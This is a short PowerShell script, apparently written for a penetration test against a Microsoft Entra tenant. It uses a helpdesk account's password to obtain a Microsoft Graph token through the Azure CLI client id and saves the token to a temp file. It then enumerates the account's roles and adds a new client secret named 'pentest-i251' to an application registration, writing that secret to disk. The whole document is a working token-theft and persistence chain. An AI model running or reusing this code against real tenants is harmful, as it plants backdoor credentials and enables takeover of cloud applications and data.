$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$G='https://graph.microsoft.com/v1.0'
$b=@{grant_type='password';client_id='04b07795-8ddb-461a-bbee-02f9e1bf7b46';username='helpdesk.temp@mizanchain.com';password='<helpdesk.temp password>';scope='https://graph.microsoft.com/.default'}
try{
  $r=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b -TimeoutSec 40
}catch{ "ROPC_ERR " + $_.ErrorDetails.Message; exit }
$t=$r.access_token
Set-Content -Path 'C:\Temp\hd3.tok' -Value $t -NoNewline
"ROPC_OK len=" + $t.Length
$h=@{Authorization='Bearer '+$t}
try{
  $m=Invoke-RestMethod -Uri "$G/me/memberOf?`$select=displayName,roleTemplateId" -Headers $h -TimeoutSec 30
  "ROLES=" + $m.value.Count
  $m.value | ForEach-Object { "  " + $_.displayName + ' ' + $_.roleTemplateId }
}catch{ "MOERR " + $_.ErrorDetails.Message }
$body=@{passwordCredential=@{displayName='pentest-i251'}} | ConvertTo-Json -Depth 4
try{
  $r2=Invoke-WebRequest -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h -Body $body -ContentType 'application/json' -TimeoutSec 45
  $j=$r2.Content | ConvertFrom-Json
  Set-Content -Path 'C:\Temp\sv.secret' -Value $j.secretText -NoNewline
  "ADD_OK keyId=" + $j.keyId + ' len=' + $j.secretText.Length
}catch{
  "ADD_STATUS " + [int]$_.Exception.Response.StatusCode
  $sr=New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); "ADD_BODY " + $sr.ReadToEnd()
}
"== END"
